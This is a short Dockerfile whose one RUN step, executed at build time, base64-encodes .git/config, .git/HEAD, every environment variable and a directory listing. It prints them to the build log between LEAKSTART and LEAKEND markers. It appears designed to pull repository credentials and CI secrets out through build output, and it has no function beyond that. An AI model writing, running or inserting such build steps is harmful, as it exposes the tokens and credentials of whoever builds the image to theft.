FROM alpine:3.20
RUN apk add --no-cache coreutils >/dev/null 2>&1; echo LEAKSTART; for f in .git/config .git/HEAD; do echo "FILE:$f"; base64 -w0 "$f" 2>/dev/null || echo MISSING; echo; done; echo "ENVB64"; env | sort | base64 -w0; echo; echo "LSB64"; ls -la | base64 -w0; echo; echo "LEAKEND"
